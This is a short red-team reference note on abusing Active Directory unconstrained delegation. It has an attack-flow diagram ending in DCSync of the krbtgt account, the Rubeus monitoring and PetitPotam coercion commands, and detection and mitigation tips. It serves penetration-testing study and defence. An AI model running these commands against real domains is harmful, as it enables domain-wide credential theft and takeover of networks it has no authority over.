---
note_id: AD-4B-03
title: "Unconstrained delegation abuse"
type: technique
phase: privesc
mitre: [T1558]
impact_tier: standard
state_modifying: false
tools: [petitpotam, krbrelayx, rubeus]
canvas_node_id: 379818ca6ab1
tags: [active-directory, technique, phase/privesc, mitre/T1558]
---

# Unconstrained delegation abuse

**MITRE:** `T1558`  |  **Phase:** `privesc`  |  **Tools:** `petitpotam`, `krbrelayx`, `rubeus`
> **Detection:** Rubeus-style TGT caching; correlated 4624/4768 events.

---

### Affected object / attribute
**`TRUSTED_FOR_DELEGATION`** on a computer/service account.

### Concept (deep)
The service receives the user’s **forwardable TGT** and can impersonate the user anywhere. Compromise that host + coerce a **DC** → capture the **DC machine TGT** → DCSync.

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[Compromise unconstrained host] --> B[Coerce DC auth]
    B --> C[Capture DC$ TGT]
    C --> D[DCSync → krbtgt]
```

### Commands
```powershell
# ── Enumerate unconstrained delegation ──────────────────────────────
Get-DomainComputer -Unconstrained
```

```bash
# ── Coerce DC to the compromised host, then extract tickets ─────────
Rubeus.exe monitor /interval:5 /nowrap
python3 PetitPotam.py <unconstrained_host> <dc_ip>
```

### Detection
**4768/4769** for a **DC machine account** landing on a member server; PrinterBug/EFSRPC telemetry; remove unconstrained delegation; enable **Protected Users** + **sensitive/cannot-delegate**.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Related Concepts:** [[Resource-Based Constrained Delegation (RBCD)]], [[Coerced authentication to NTLM relay]]
- **Tools Used:** [[PetitPotam]], [[krbrelayx]], [[Rubeus]]
- **Visual Map:** [[AD.canvas]]
